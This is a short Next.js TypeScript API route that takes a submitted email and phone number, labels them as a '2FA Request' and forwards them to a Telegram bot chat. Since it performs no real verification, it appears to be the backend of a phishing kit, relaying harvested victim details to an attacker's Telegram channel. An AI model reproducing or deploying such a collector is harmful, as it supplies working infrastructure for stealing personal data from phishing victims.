import { NextResponse } from "next/server";

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN_R || "";
const CHAT_ID = process.env.TELEGRAM_CHAT_ID || "";
export const runtime = "nodejs";
export async function POST(req: Request) {
  try {
    const { email, phone } = await req.json();

    const message = `
<b>2FA Request</b>
<b>Email:</b> ${email || "N/A"}
<b>Phone:</b> ${phone || "N/A"}
    `.trim();

    const telegramRes = await fetch(
      `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`,
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: message,
          parse_mode: "HTML",
        }),
      },
    );

    if (!telegramRes.ok) {
      const error = await telegramRes.text();
      return NextResponse.json({ error }, { status: telegramRes.status });
    }

    return NextResponse.json({ success: true });
  } catch (err: any) {
    return NextResponse.json(
      { error: "Telegram request failed", detail: err.message },
      { status: 500 },
    );
  }
}

export function GET() {
  return NextResponse.json(
    { error: "GET method not allowed" },
    { status: 405 },
  );
}
